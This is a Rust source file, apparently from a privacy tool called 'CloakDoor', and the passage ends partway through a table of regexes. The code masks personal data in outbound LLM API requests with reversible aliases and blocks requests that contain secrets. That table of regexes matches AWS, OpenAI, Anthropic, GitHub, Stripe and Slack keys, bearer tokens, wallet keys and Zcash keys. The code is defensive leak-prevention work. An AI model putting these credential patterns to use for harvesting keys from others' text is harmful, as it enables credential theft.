use std::borrow::Cow;
use std::collections::{BTreeMap, HashMap, HashSet};
use std::ops::Bound;
use std::sync::{Arc, OnceLock};
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use thiserror::Error;
use crate::neural_pii::{NeuralDetectionError, NeuralSpan, NeuralSpanDetector};
macro_rules! static_regex {
    ($name:ident, $pat:expr) => { fn $name() -> &'static Regex { static RE: OnceLock<Regex> = OnceLock::new(); RE.get_or_init(|| Regex::new($pat).unwrap()) } };
}
/// Policy governing outbound cloud behavior when Neural PII is enabled and unavailable.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize, Default)]
pub enum NeuralPIIFailurePolicy { #[default] #[serde(rename = "block")] Block, #[serde(rename = "allow_degraded_regex_only")] AllowDegradedRegexOnly }
/// Configuration snapshot for `CloakDoor`'s pre-send Privacy Shield.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)] #[serde(rename_all = "camelCase")]
pub struct PrivacyShieldPolicy { pub block_secrets: bool, pub mask_entities: bool, pub neural_pii: bool, pub neural_pii_failure_policy: NeuralPIIFailurePolicy, pub private_terms: Vec<String> }
impl Default for PrivacyShieldPolicy {
    fn default() -> Self { Self { block_secrets: true, mask_entities: true, neural_pii: false, neural_pii_failure_policy: NeuralPIIFailurePolicy::Block, private_terms: Vec::new() } }
}
impl PrivacyShieldPolicy {
    pub fn disabled() -> Self { Self { block_secrets: false, mask_entities: false, ..Self::default() } }
    pub fn is_active(&self) -> bool { self.block_secrets || self.mask_entities }
    pub fn parse_private_terms(raw: &str) -> Vec<String> {
        let mut seen = HashSet::new();
        raw.split([',', '\n', '\r', ';']).map(str::trim).filter(|t| t.chars().count() >= 2 && seen.insert(t.to_lowercase())).map(str::to_string).collect()
    }
}
/// A deterministic pre-send Private Data Mask credential match. Structurally never retains raw secret values.
#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub struct SecretFinding { pub kind: String }
impl SecretFinding { pub fn new(kind: impl Into<String>) -> Self { Self { kind: kind.into() } } }
#[derive(Debug, Error, Clone, PartialEq, Eq)]
pub enum PrivacyShieldError {
    #[error("{message}")] SecretBlocked { kinds: Vec<String>, message: String },
    #[error("{message}")] NeuralPiiUnavailable { reason: String, message: String },
    #[error("{0}")] InvalidJson(String),
    #[error("{0}")] EncodeFailed(String),
}
/// Result of applying `PrivacyShield` to an outbound OpenAI JSON request.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RequestProtection { pub data: Vec<u8>, pub masked_count: usize, pub degraded_privacy_reason: Option<String> }
const STRUCTURED_ALIAS_PREFIXES: [&str; 5] = ["[PATH_", "[EMAIL_", "[ETH_", "[ENS_", "[IP_"];

fn is_structured_alias_token(token: &str) -> bool {
    STRUCTURED_ALIAS_PREFIXES.iter().any(|p| token.starts_with(p))
}

pub(crate) struct CompiledPrivateTerms {
    regex: Regex,
    canonical_by_lower: HashMap<String, String>,
}

impl CompiledPrivateTerms {
    pub(crate) fn compile(private_terms: &[String]) -> Option<Self> {
        if private_terms.is_empty() {
            return None;
        }
        let (mut canonical_by_lower, mut cleaned) = (HashMap::new(), Vec::new());
        for raw in private_terms {
            let t = raw.trim();
            if t.chars().count() >= 2 {
                canonical_by_lower.entry(t.to_lowercase()).or_insert_with(|| {
                    cleaned.push(t.to_string());
                    t.to_string()
                });
            }
        }
        cleaned.sort_by_key(|b| std::cmp::Reverse(b.len()));
        let regex = build_combined_terms_regex(&cleaned, true)?;
        Some(Self { regex, canonical_by_lower })
    }
}

#[derive(Debug)]
struct CompiledAliasMatcher {
    rev: u64,
    path_regex: Option<Regex>,
    path_map: HashMap<String, String>,
    ci_regex: Option<Regex>,
    ci_map: HashMap<String, String>,
}

impl CompiledAliasMatcher {
    fn compile(reverse: &BTreeMap<String, String>, include_structured: bool, rev: u64) -> Self {
        let ((mut path_terms, mut path_map), (mut ci_terms, mut ci_map)) =
            ((Vec::new(), HashMap::new()), (Vec::new(), HashMap::new()));
        for (alias_token, original) in reverse {
            if original.chars().count() < 2
                || is_alias_token(original)
                || (!include_structured && is_structured_alias_token(alias_token))
            {
                continue;
            }
            if alias_token.starts_with("[PATH_") {
                path_map.entry(original.clone()).or_insert_with(|| {
                    path_terms.push(original.clone());
                    alias_token.clone()
                });
            } else {
                ci_map.entry(original.to_lowercase()).or_insert_with(|| {
                    ci_terms.push(original.clone());
                    alias_token.clone()
                });
            }
        }
        path_terms.sort_by_key(|b| std::cmp::Reverse(b.len()));
        ci_terms.sort_by_key(|b| std::cmp::Reverse(b.len()));
        Self {
            rev,
            path_regex: build_combined_terms_regex(&path_terms, false),
            path_map,
            ci_regex: build_combined_terms_regex(&ci_terms, true),
            ci_map,
        }
    }

    fn apply(&self, text: &str) -> (Option<String>, usize) {
        let (mut current, mut total) = (Cow::Borrowed(text), 0usize);
        if let Some(re) = &self.path_regex
            && (current.contains('/') || current.contains('\\'))
        {
            let (u, c) = replace_non_alias_matches(&current, re, |s, st, en, val| {
                term_word_boundaries_ok(s, st, en, val)
                    .then(|| self.path_map.get(val).map(|a| Cow::Borrowed(a.as_str())))
                    .flatten()
            });
            if let Some(u) = u {
                current = Cow::Owned(u);
                total += c;
            }
        }
        if let Some(re) = &self.ci_regex {
            let (u, c) = replace_non_alias_matches(&current, re, |s, st, en, val| {
                term_word_boundaries_ok(s, st, en, val)
                    .then(|| self.ci_map.get(&val.to_lowercase()).map(|a| Cow::Borrowed(a.as_str())))
                    .flatten()
            });
            if let Some(u) = u {
                current = Cow::Owned(u);
                total += c;
            }
        }
        (if total > 0 { Some(current.into_owned()) } else { None }, total)
    }
}

/// Conversation/app-local reversible alias map kept strictly in memory.
#[derive(Debug, Clone, Default)]
pub struct RedactionMap {
    forward: HashMap<String, String>,
    reverse: BTreeMap<String, String>,
    counters: HashMap<String, usize>,
    non_structured_rev: u64,
    non_structured_matcher: Option<Arc<CompiledAliasMatcher>>,
}
struct EntityRule { kind: &'static str, case_insensitive: bool, may_match: fn(&str) -> bool, regex: fn() -> &'static Regex, accept: fn(&str, usize, usize, &str) -> bool }
fn has_valid_email_tld(val: &str) -> bool {
    let Some((_, domain)) = val.rsplit_once('@') else {
        return false;
    };
    domain
        .rsplit('.')
        .next()
        .is_some_and(|tld| tld.len() >= 2 && tld.bytes().any(|b| b.is_ascii_alphabetic()))
}

const ENTITY_RULES: &[EntityRule] = &[
    EntityRule { kind: "PATH", case_insensitive: false, may_match: |s| s.contains("/Users/") || s.contains("/home/"), regex: unix_home_path_regex, accept: |s, start, _, val| !is_alias_token(val) && !prev_byte_matches(s, start, is_ascii_word_byte) },
    EntityRule { kind: "PATH", case_insensitive: false, may_match: |s| [":\\Users\\", ":/Users/", ":\\users\\", ":/users/"].iter().any(|p| s.contains(p)), regex: windows_home_path_regex, accept: |s, start, _, val| !is_alias_token(val) && !prev_byte_matches(s, start, is_ascii_word_byte) },
    EntityRule {
        kind: "EMAIL",
        case_insensitive: true,
        may_match: |s| s.as_bytes().contains(&b'@'),
        regex: email_regex,
        accept: |s, start, end, val| {
            !is_alias_token(val)
                && has_valid_email_tld(val)
                && !prev_byte_matches(s, start, is_email_local_byte)
                && !next_byte_matches(s, end, is_email_trail_byte)
                && !s.get(end..).is_some_and(|r| {
                    r.starts_with('.')
                        && r.as_bytes()
                            .get(1)
                            .is_some_and(|&b| b.is_ascii_alphanumeric() || b == b'-')
                })
        },
    },
    EntityRule { kind: "SHIELDED_ADDR", case_insensitive: true, may_match: |s| s.contains("0zk1") || s.contains("u1") || s.contains("zs1") || s.contains("SEAL_"), regex: shielded_address_regex, accept: |s, start, end, val| !is_alias_token(val) && !prev_byte_matches(s, start, is_ascii_word_byte) && !next_byte_matches(s, end, is_ascii_word_byte) },
    EntityRule { kind: "NOTE_REF", case_insensitive: true, may_match: |s| (s.contains("0x") || s.contains("0X")) && (contains_ascii_case_insensitive(s, "commitment") || contains_ascii_case_insensitive(s, "nullifier")), regex: note_ref_regex, accept: |_, _, _, val| !is_alias_token(val) },
    EntityRule { kind: "ETH", case_insensitive: true, may_match: |s| s.contains("0x") || s.contains("0X"), regex: eth_address_regex, accept: |s, start, end, val| !is_alias_token(val) && !prev_byte_matches(s, start, |b| b.is_ascii_hexdigit()) && !next_byte_matches(s, end, |b| b.is_ascii_hexdigit()) },
    EntityRule { kind: "ENS", case_insensitive: true, may_match: |s| contains_ascii_case_insensitive(s, ".eth"), regex: ens_regex, accept: |s, start, end, val| !is_alias_token(val) && !prev_byte_matches(s, start, is_ens_prev_byte) && !next_byte_matches(s, end, is_ens_next_byte) },
    EntityRule { kind: "IP", case_insensitive: true, may_match: has_digit_dot_digit, regex: ipv4_regex, accept: |s, start, end, val| !is_alias_token(val) && val != "127.0.0.1" && val != "0.0.0.0" && !val.starts_with("127.") && !prev_byte_matches(s, start, |b| b.is_ascii_digit() || b == b'.') && !next_byte_matches(s, end, |b| b.is_ascii_digit() || b == b'.') },
];
impl RedactionMap {
    pub fn new() -> Self { Self::default() }
    pub fn is_empty(&self) -> bool { self.reverse.is_empty() }
    pub fn len(&self) -> usize { self.reverse.len() }
    pub fn aliases(&self) -> &BTreeMap<String, String> { &self.reverse }
    pub fn mask(&mut self, text: &str, private_terms: &[String]) -> (String, usize) {
        if text.is_empty() {
            return (String::new(), 0);
        }
        let compiled = CompiledPrivateTerms::compile(private_terms);
        let (masked, count) = self.mask_direct(text, compiled.as_ref());
        (masked.unwrap_or_else(|| text.to_string()), count)
    }
    pub fn mask_with_neural(
        &mut self,
        text: &str,
        private_terms: &[String],
        neural: Option<&dyn NeuralSpanDetector>,
    ) -> Result<(String, usize), NeuralDetectionError> {
        if text.is_empty() {
            return Ok((String::new(), 0));
        }
        let compiled = CompiledPrivateTerms::compile(private_terms);
        let Some(detector) = neural else {
            let (masked, count) = self.mask_direct(text, compiled.as_ref());
            return Ok((masked.unwrap_or_else(|| text.to_string()), count));
        };
        let mut working = self.clone();
        let mut current = Cow::Borrowed(text);
        let mut total = working.apply_pre_neural(&mut current, compiled.as_ref());
        let spans = detector.detect_spans(&current)?;
        if !spans.is_empty() {
            let (u, c) = working.replace_neural_spans(&current, &spans);
            if c > 0 {
                current = Cow::Owned(u);
                total += c;
            }
        }
        total += working.apply_known_aliases_cached(&mut current);
        *self = working;
        Ok((current.into_owned(), total))
    }
    pub(crate) fn mask_in_place_compiled(
        &mut self,
        text: &mut String,
        compiled_terms: Option<&CompiledPrivateTerms>,
    ) -> usize {
        let (masked, count) = self.mask_direct(text, compiled_terms);
        if let Some(u) = masked {
            *text = u;
        }
        count
    }
    fn mask_direct(&mut self, text: &str, compiled_terms: Option<&CompiledPrivateTerms>) -> (Option<String>, usize) {
        if text.is_empty() {
            return (None, 0);
        }
        let mut current = Cow::Borrowed(text);
        let total = self.apply_pre_neural(&mut current, compiled_terms) + self.apply_known_aliases_cached(&mut current);
        (if total > 0 { Some(current.into_owned()) } else { None }, total)
    }
    fn apply_pre_neural(&mut self, current: &mut Cow<'_, str>, compiled_terms: Option<&CompiledPrivateTerms>) -> usize {
        self.reserve_existing_aliases(current);
        let mut total = 0usize;
        for rule in ENTITY_RULES {
            if (rule.may_match)(current) {
                let (u, c) = replace_non_alias_matches(current, (rule.regex)(), |s, st, en, v| {
                    (rule.accept)(s, st, en, v)
                        .then(|| Cow::Owned(self.alias(v, rule.kind, rule.case_insensitive, None)))
                });
                if let Some(u) = u {
                    *current = Cow::Owned(u);
                    total += c;
                }
            }
        }
        if let Some(terms) = compiled_terms {
            let (u, c) = self.replace_private_terms_compiled(current, terms);
            if let Some(u) = u {
                *current = Cow::Owned(u);
                total += c;
            }
        }
        total
    }
    fn replace_neural_spans(&mut self, text: &str, spans: &[NeuralSpan]) -> (String, usize) {
        let alias_ranges = find_alias_ranges(text);
        let mut sorted: Vec<&NeuralSpan> = spans.iter().filter(|s| s.range.start < s.range.end && s.range.end <= text.len() && text.is_char_boundary(s.range.start) && text.is_char_boundary(s.range.end)).collect();
        sorted.sort_by_key(|s| (s.range.start, std::cmp::Reverse(s.range.end)));
        let (mut out, mut copied_up_to, mut alias_idx, mut count) = (String::new(), 0, 0, 0);
        for span in sorted {
            let slice = &text[span.range.start..span.range.end];
            let trimmed_start = slice.trim_start();
            if trimmed_start.is_empty() { continue; }
            let start = span.range.start + (slice.len() - trimmed_start.len());
            let val = trimmed_start.trim_end();
            let end = start + val.len();
            if start < copied_up_to || overlaps_sorted_ranges(start, end, &alias_ranges, &mut alias_idx) { continue; }
            if val.chars().count() < 2 || is_alias_token(val) || val.contains('[') || val.contains(']') { continue; }
            if count == 0 { out.reserve(text.len()); }
            out.push_str(&text[copied_up_to..start]); out.push_str(&self.alias(val, span.kind, true, None));
            copied_up_to = end; count += 1;
        }
        if count == 0 { return (text.to_string(), 0); }
        out.push_str(&text[copied_up_to..]); (out, count)
    }
    pub fn apply_existing_aliases(&self, text: &str) -> String {
        if text.is_empty() || self.reverse.is_empty() {
            return text.to_string();
        }
        CompiledAliasMatcher::compile(&self.reverse, true, 0)
            .apply(text)
            .0
            .unwrap_or_else(|| text.to_string())
    }
    pub fn restore(&self, text: &str) -> String { self.restore_counting(text).0 }
    pub fn restore_counting(&self, text: &str) -> (String, usize) {
        if self.reverse.is_empty() || text.is_empty() { return (text.to_string(), 0); }
        let bytes = text.as_bytes();
        let (mut out, mut copied_up_to, mut restored, mut cursor) = (String::new(), 0, 0, 0);
        while let Some(rel) = bytes[cursor..].iter().position(|&b| b == b'[') {
            let open = cursor + rel;
            if let Some(close) = scan_alias_close(bytes, open) && let Some(original) = self.reverse.get(&text[open..=close]) {
                if restored == 0 { out.reserve(text.len() + 64); }
                out.push_str(&text[copied_up_to..open]); out.push_str(original);
                copied_up_to = close + 1; cursor = copied_up_to; restored += 1; continue;
            }
            cursor = open + 1;
        }
        if restored == 0 { return (text.to_string(), 0); }
        out.push_str(&text[copied_up_to..]); (out, restored)
    }
    pub fn is_alias_prefix(&self, candidate: &str) -> bool {
        if !candidate.starts_with('[') || self.reverse.is_empty() || candidate.len() > 28 {
            return false;
        }
        self.reverse
            .range::<str, _>((Bound::Excluded(candidate), Bound::Unbounded))
            .next()
            .is_some_and(|(a, _)| a.starts_with(candidate))
    }
    fn reserve_existing_aliases(&mut self, text: &str) {
        let bytes = text.as_bytes(); let mut cursor = 0usize;
        while let Some(rel) = bytes[cursor..].iter().position(|&b| b == b'[') {
            let open = cursor + rel;
            if let Some(close) = scan_alias_close(bytes, open) {
                let (token, inner) = (&text[open..=close], &text[open + 1..close]);
                if let Some((kind, num)) = inner.split_once('_') && !kind.is_empty() && kind.bytes().all(|b| b.is_ascii_uppercase()) && !num.is_empty() && num.bytes().all(|b| b.is_ascii_digit()) && let Ok(n) = num.parse::<usize>() && n > 0 && !self.reverse.contains_key(token) {
                    let entry = self.counters.entry(kind.to_string()).or_insert(0); *entry = (*entry).max(n);
                }
                cursor = close + 1;
            } else { cursor = open + 1; }
        }
    }
    fn alias(&mut self, original: &str, kind: &str, case_insensitive_key: bool, canonical_original: Option<&str>) -> String {
        let lookup_key = if case_insensitive_key {
            format!("{kind}:{}", original.to_lowercase())
        } else {
            format!("{kind}:{original}")
        };
        if let Some(existing) = self.forward.get(&lookup_key) {
            return existing.clone();
        }
        let mut next = self.counters.get(kind).copied().unwrap_or(0) + 1;
        let mut token = format!("[{kind}_{next}]");
        while self.reverse.contains_key(&token) {
            next += 1;
            token = format!("[{kind}_{next}]");
        }
        let stored_original = canonical_original.unwrap_or(original);
        if stored_original.chars().count() >= 2
            && !is_alias_token(stored_original)
            && !is_structured_alias_token(&token)
        {
            self.non_structured_rev += 1;
        }
        self.counters.insert(kind.to_string(), next);
        self.forward.insert(lookup_key, token.clone());
        self.reverse.insert(token.clone(), stored_original.to_string());
        token
    }
    fn replace_private_terms_compiled(
        &mut self,
        text: &str,
        terms: &CompiledPrivateTerms,
    ) -> (Option<String>, usize) {
        replace_non_alias_matches(text, &terms.regex, |s, start, end, val| {
            if is_alias_token(val) || !term_word_boundaries_ok(s, start, end, val) {
                return None;
            }
            let canonical = terms.canonical_by_lower.get(&val.to_lowercase()).map(String::as_str);
            Some(Cow::Owned(self.alias(val, "ENTITY", true, canonical)))
        })
    }
    fn apply_known_aliases_cached(&mut self, current: &mut Cow<'_, str>) -> usize {
        if self.non_structured_rev == 0 {
            return 0;
        }
        if self
            .non_structured_matcher
            .as_ref()
            .is_none_or(|m| m.rev != self.non_structured_rev)
        {
            self.non_structured_matcher = Some(Arc::new(CompiledAliasMatcher::compile(
                &self.reverse,
                false,
                self.non_structured_rev,
            )));
        }
        let Some(matcher) = &self.non_structured_matcher else {
            return 0;
        };
        let (u, c) = matcher.apply(current);
        if let Some(u) = u {
            *current = Cow::Owned(u);
        }
        c
    }
}
/// Chunk-boundary-safe incremental alias restorer for streamed assistant responses.
#[derive(Debug, Clone)]
pub struct StreamingUnscrubber { map: Arc<RedactionMap>, pending: String }
impl StreamingUnscrubber {
    pub fn new(map: RedactionMap) -> Self { Self::from_arc(Arc::new(map)) }
    pub fn from_arc(map: Arc<RedactionMap>) -> Self { Self { map, pending: String::new() } }
    pub fn push(&mut self, chunk: &str) -> String {
        if chunk.is_empty() { return String::new(); }
        self.pending.push_str(chunk);
        if self.map.is_empty() { return std::mem::take(&mut self.pending); }
        if let Some(idx) = self.pending.rfind('[') {
            let tail = &self.pending[idx..];
            if self.map.is_alias_prefix(tail) {
                let prefix = &self.pending[..idx];
                let restored = if prefix.is_empty() { String::new() } else { self.map.restore(prefix) };
                self.pending = tail.to_string(); return restored;
            }
        }
        let out = self.map.restore(&self.pending); self.pending.clear(); out
    }
    pub fn finish(&mut self) -> String { if self.pending.is_empty() { String::new() } else { let out = self.map.restore(&self.pending); self.pending.clear(); out } }
}
/// Deterministic pre-send Private Data Mask (credential catcher + reversible Rewrite/Rehydration shield) for `CloakDoor`.
pub struct PrivacyShield;
impl PrivacyShield {
    pub fn strip_invisible_smuggling_chars(text: &str) -> Cow<'_, str> {
        if text.is_ascii() || !text.chars().any(is_invisible_smuggling_char) { Cow::Borrowed(text) } else { Cow::Owned(text.chars().filter(|&c| !is_invisible_smuggling_char(c)).collect()) }
    }
    pub fn detect_secrets(text: &str) -> Vec<SecretFinding> {
        if text.len() < 12 { return Vec::new(); }
        let scan_text = Self::strip_invisible_smuggling_chars(text);
        if scan_text.len() < 12 { return Vec::new(); }
        let (mut seen, mut findings) = (HashSet::new(), Vec::new());
        if scan_text.contains("PRIVATE KEY") && !find_pem_private_key_spans(&scan_text, true).is_empty() && seen.insert("Private Key (PEM)") {
            findings.push(SecretFinding::new("Private Key (PEM)"));
        }
        for rule in secret_rules() {
            if (rule.may_match)(&scan_text) && !collect_rule_spans(rule, &scan_text, true).is_empty() && seen.insert(rule.kind) {
                findings.push(SecretFinding::new(rule.kind));
            }
        }
        if !seen.contains("Seed Phrase")
            && (!find_labeled_seed_phrase_spans(&scan_text, true).is_empty() || !find_bare_bip39_24_spans(&scan_text, true).is_empty())
            && seen.insert("Seed Phrase")
        {
            findings.push(SecretFinding::new("Seed Phrase"));
        }
        if (scan_text.as_bytes().contains(&b'=') || scan_text.as_bytes().contains(&b':')) && has_env_secret_hint(&scan_text) && find_env_secret_spans(&scan_text).next().is_some() && seen.insert("Env Secret") {
            findings.push(SecretFinding::new("Env Secret"));
        }
        findings
    }
    pub fn scrub_secrets(text: &str) -> (String, usize) {
        if text.len() < 12 { return (text.to_string(), 0); }
        let (mut current, mut total) = (Self::strip_invisible_smuggling_chars(text).into_owned(), 0usize);
        if current.contains("PRIVATE KEY") {
            let spans = find_pem_private_key_spans(&current, false);
            if !spans.is_empty() { current = replace_spans_with_placeholder(&current, &spans, "[REDACTED_SECRET]"); total += spans.len(); }
        }
        for rule in secret_rules() {
            if (rule.may_match)(&current) {
                let spans = collect_rule_spans(rule, &current, false);
                if !spans.is_empty() { current = replace_spans_with_placeholder(&current, &spans, "[REDACTED_SECRET]"); total += spans.len(); }
            }
        }
        let labeled_seeds = find_labeled_seed_phrase_spans(&current, false);
        if !labeled_seeds.is_empty() { current = replace_spans_with_placeholder(&current, &labeled_seeds, "[REDACTED_SECRET]"); total += labeled_seeds.len(); }
        let bare_seeds = find_bare_bip39_24_spans(&current, false);
        if !bare_seeds.is_empty() { current = replace_spans_with_placeholder(&current, &bare_seeds, "[REDACTED_SECRET]"); total += bare_seeds.len(); }
        if current.as_bytes().contains(&b'=') || current.as_bytes().contains(&b':') {
            let spans: Vec<_> = find_env_secret_spans(&current).collect();
            if !spans.is_empty() { current = replace_spans_with_placeholder(&current, &spans, "[REDACTED_SECRET]"); total += spans.len(); }
        }
        if total > 0 { (current, total) } else { (text.to_string(), 0) }
    }
    pub fn scan_request_json_for_secrets(body: &[u8]) -> Vec<SecretFinding> {
        let (mut seen, mut all) = (HashSet::new(), Vec::new());
        if scan_json_stream_for_secrets(body, &mut seen, &mut all).is_err() { return Self::detect_secrets(&String::from_utf8_lossy(body)); }
        all
    }
    pub fn secret_blocked_message(kinds: &[String]) -> String { format!("Blocked before sending: detected {} in outbound request. Nothing sent. Remove the secret and retry.", kinds.join(", ")) }
    pub fn scrub_secrets_in_request_json(body: &[u8]) -> Option<(Vec<u8>, usize)> {
        let mut root = serde_json::from_slice::<Value>(body).ok()?; let mut total = 0usize;
        scrub_secrets_in_value(&mut root, &mut total); if total == 0 { return None; }
        let updated = serde_json::to_vec(&root).ok()?;
        Self::scan_request_json_for_secrets(&updated).is_empty().then_some((updated, total))
    }
    pub fn protect_request_json(body: &[u8], map: &mut RedactionMap, policy: &PrivacyShieldPolicy) -> Result<RequestProtection, PrivacyShieldError> {
        Self::protect_request_json_with_neural(body, map, policy, None)
    }
    pub fn protect_request_json_with_neural(
        body: &[u8],
        map: &mut RedactionMap,
        policy: &PrivacyShieldPolicy,
        neural_detector: Option<&dyn NeuralSpanDetector>,
    ) -> Result<RequestProtection, PrivacyShieldError> {
        let passthrough = |degraded_privacy_reason| RequestProtection {
            data: body.to_vec(),
            masked_count: 0,
            degraded_privacy_reason,
        };
        if !policy.is_active() {
            return Ok(passthrough(None));
        }
        let block_if_secrets = |findings: Vec<SecretFinding>| -> Result<(), PrivacyShieldError> {
            if findings.is_empty() {
                return Ok(());
            }
            let kinds: Vec<String> = findings.into_iter().map(|f| f.kind).collect();
            Err(PrivacyShieldError::SecretBlocked {
                message: Self::secret_blocked_message(&kinds),
                kinds,
            })
        };
        let invalid_json_err = || {
            PrivacyShieldError::InvalidJson(
                "Blocked before sending: outbound request JSON could not be parsed safely by Privacy Shield.".into(),
            )
        };
        let block_or_invalid = |mut seen: HashSet<String>, mut findings: Vec<SecretFinding>| -> PrivacyShieldError {
            for f in Self::detect_secrets(&String::from_utf8_lossy(body)) {
                if seen.insert(f.kind.clone()) {
                    findings.push(f);
                }
            }
            block_if_secrets(findings).err().unwrap_or_else(invalid_json_err)
        };
        if !policy.mask_entities {
            let (mut seen, mut findings) = (HashSet::new(), Vec::new());
            return match scan_json_stream_for_secrets(body, &mut seen, &mut findings) {
                Ok(is_object) => {
                    block_if_secrets(findings)?;
                    if is_object { Ok(passthrough(None)) } else { Err(invalid_json_err()) }
                }
                Err(_) => Err(block_or_invalid(seen, findings)),
            };
        }
        let mut root = if policy.block_secrets {
            let (mut seen, mut findings) = (HashSet::new(), Vec::new());
            match parse_json_scanning_secrets(body, &mut seen, &mut findings) {
                Ok(val) => {
                    block_if_secrets(findings)?;
                    match val {
                        Value::Object(obj) => obj,
                        _ => return Err(invalid_json_err()),
                    }
                }
                Err(_) => return Err(block_or_invalid(seen, findings)),
            }
        } else {
            let Ok(Value::Object(root)) = serde_json::from_slice::<Value>(body) else {
                return Err(invalid_json_err());
            };
            root
        };
        let compiled_terms = CompiledPrivateTerms::compile(&policy.private_terms);
        let terms_ref = compiled_terms.as_ref();
        let mut neural_ctx =
            NeuralMaskContext::new(policy.neural_pii, policy.neural_pii_failure_policy, neural_detector)?;
        let (mut working_map, mut total_masked) = (map.clone(), 0usize);
        if let Some(Value::Array(messages)) = root.get_mut("messages") {
            for obj in messages.iter_mut().filter_map(Value::as_object_mut) {
                total_masked += mask_message(obj, &mut working_map, terms_ref, &mut neural_ctx)?;
            }
        }
        if let Some(Value::Array(tools)) = root.get_mut("tools") {
            for obj in tools.iter_mut().filter_map(Value::as_object_mut) {
                total_masked += mask_tool_definition(obj, &mut working_map, terms_ref);
            }
        }
        if let Some(Value::Array(functions)) = root.get_mut("functions") {
            for obj in functions.iter_mut().filter_map(Value::as_object_mut) {
                total_masked += mask_function_spec(obj, &mut working_map, terms_ref);
            }
        }
        for top_key in ["system", "instructions"] {
            if let Some(val) = root.get_mut(top_key) {
                total_masked += mask_text_or_parts(val, false, &mut working_map, terms_ref, &mut neural_ctx)?;
            }
        }
        if let Some(input_val) = root.get_mut("input") {
            total_masked += mask_responses_input(input_val, &mut working_map, terms_ref, &mut neural_ctx)?;
        }
        if let Some(metadata) = root.get_mut("metadata") {
            total_masked += mask_value_strings_recursively(metadata, &mut working_map, terms_ref);
        }
        let degraded_privacy_reason = neural_ctx.degraded_reason;
        *map = working_map;
        if total_masked == 0 {
            return Ok(passthrough(degraded_privacy_reason));
        }
        let encoded = serde_json::to_vec(&Value::Object(root)).map_err(|_| {
            PrivacyShieldError::EncodeFailed(
                "Blocked before sending: Privacy Shield could not re-encode the masked request.".into(),
            )
        })?;
        Ok(RequestProtection { data: encoded, masked_count: total_masked, degraded_privacy_reason })
    }
    /// Restores aliases ONLY inside human-facing assistant text, NEVER inside `tool_calls` or `function_call` arguments.
    pub fn restore_completion_json(completion: &[u8], map: &RedactionMap) -> (Vec<u8>, usize) {
        if map.is_empty() { return (completion.to_vec(), 0); }
        let Ok(mut root) = serde_json::from_slice::<Value>(completion) else { return (completion.to_vec(), 0); };
        let Some(choices) = root.get_mut("choices").and_then(Value::as_array_mut) else { return (completion.to_vec(), 0); };
        let mut changed = 0usize;
        for message in choices.iter_mut().filter_map(|c| c.get_mut("message").and_then(Value::as_object_mut)) {
            match message.get_mut("content") {
                Some(Value::String(text)) => changed += restore_in_place(text, map),
                Some(Value::Array(parts)) => { for part in parts.iter_mut() { if let Some(Value::String(text)) = part.as_object_mut().and_then(|o| o.get_mut("text")) { changed += restore_in_place(text, map); } } }
                _ => {}
            }
            for key in ["reasoning_content", "reasoning"] { if let Some(Value::String(text)) = message.get_mut(key) { changed += restore_in_place(text, map); } }
        }
        if changed == 0 { return (completion.to_vec(), 0); }
        serde_json::to_vec(&root).map_or_else(|_| (completion.to_vec(), 0), |b| (b, changed))
    }
}
// --- Secret Rules & Helpers ---
struct SecretRule { kind: &'static str, regex: Regex, may_match: fn(&str) -> bool, filter: RuleFilter }
#[derive(Clone, Copy)] enum RuleFilter { None, ExcludeAnthropicPrefix, BearerPlaceholderCheck }
type SecretRuleSpec = (&'static str, &'static str, fn(&str) -> bool, RuleFilter);
const SECRET_RULE_SPECS: &[SecretRuleSpec] = &[
    ("AWS Access Key", r"\b(?:AKIA|ASIA)[0-9A-Z]{16}\b", |s| s.contains("AKIA") || s.contains("ASIA"), RuleFilter::None),
    ("Anthropic API Key", r"\bsk-ant-[A-Za-z0-9_-]{20,}\b", |s| s.contains("sk-ant-"), RuleFilter::None),
    ("Pearl API Key", r"\bsk-prl-infapi-[A-Za-z0-9_-]{12,}\b", |s| s.contains("sk-prl-infapi-"), RuleFilter::None),
    ("OpenAI API Key", r"\bsk-(?:proj-|svcacct-|live-)?[A-Za-z0-9_-]{20,}\b", |s| s.contains("sk-"), RuleFilter::ExcludeAnthropicPrefix),
    ("GitHub Token", r"\b(?:(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{22,})\b", |s| ["ghp_", "gho_", "ghu_", "ghs_", "ghr_", "github_pat_"].iter().any(|p| s.contains(p)), RuleFilter::None),
    ("Stripe Live Key", r"\b(?:sk|rk)_live_[A-Za-z0-9]{16,}\b", |s| s.contains("_live_"), RuleFilter::None),
    ("Slack Token", r"\bxox[baprs]-[A-Za-z0-9-]{10,}\b", |s| s.contains("xox"), RuleFilter::None),
    ("JWT", r"\beyJ[A-Za-z0-9_-]{8,}\.e[wy][A-Za-z0-9_-]{6,}\.[A-Za-z0-9_-]{8,}\b", |s| s.contains("eyJ"), RuleFilter::None),
    ("Bearer Token", r#"(?i)authorization["']?[ \t]*[:=][ \t]*["']?bearer[ \t]+([A-Za-z0-9._~+/=-]{20,})"#, |s| contains_ascii_case_insensitive(s, "bearer"), RuleFilter::BearerPlaceholderCheck),
    ("Wallet Private Key", r#"(?i)(?:private[_ -]?key|privkey|wallet[_ -]?key|eth[_ -]?key|signer[_ -]?key)["']?[ \t]*[:=\s][ \t]*\|?[ \t]*\n?[ \t]*["']?(?:0x)?[0-9a-f]{64}\b"#, |s| contains_ascii_case_insensitive(s, "key"), RuleFilter::None),
    ("Zcash Spending Key", r"(?i)\bsecret-extended-key-(?:main|test)1[02-9ac-hj-np-z]{40,}\b", |s| s.as_bytes().contains(&b'1') && contains_ascii_case_insensitive(s, "secret-extended-key-"), RuleFilter::None),
    ("Zcash Unified Viewing Key", r"(?i)\b(?:uview|uviewtest|uivk|uivktest)1[02-9ac-hj-np-z]{40,}\b", |s| s.as_bytes().contains(&b'1') && (contains_ascii_case_insensitive(s, "uview") || contains_ascii_case_insensitive(s, "uivk")), RuleFilter::None),
    ("Zcash Sapling Viewing Key", r"(?i)\bzxviews?(?:testsapling)?1[02-9ac-hj-np-z]{40,}\b", |s| s.as_bytes().contains(&b'1') && contains_ascii_case_insensitive(s, "zxview"), RuleFilter::None),
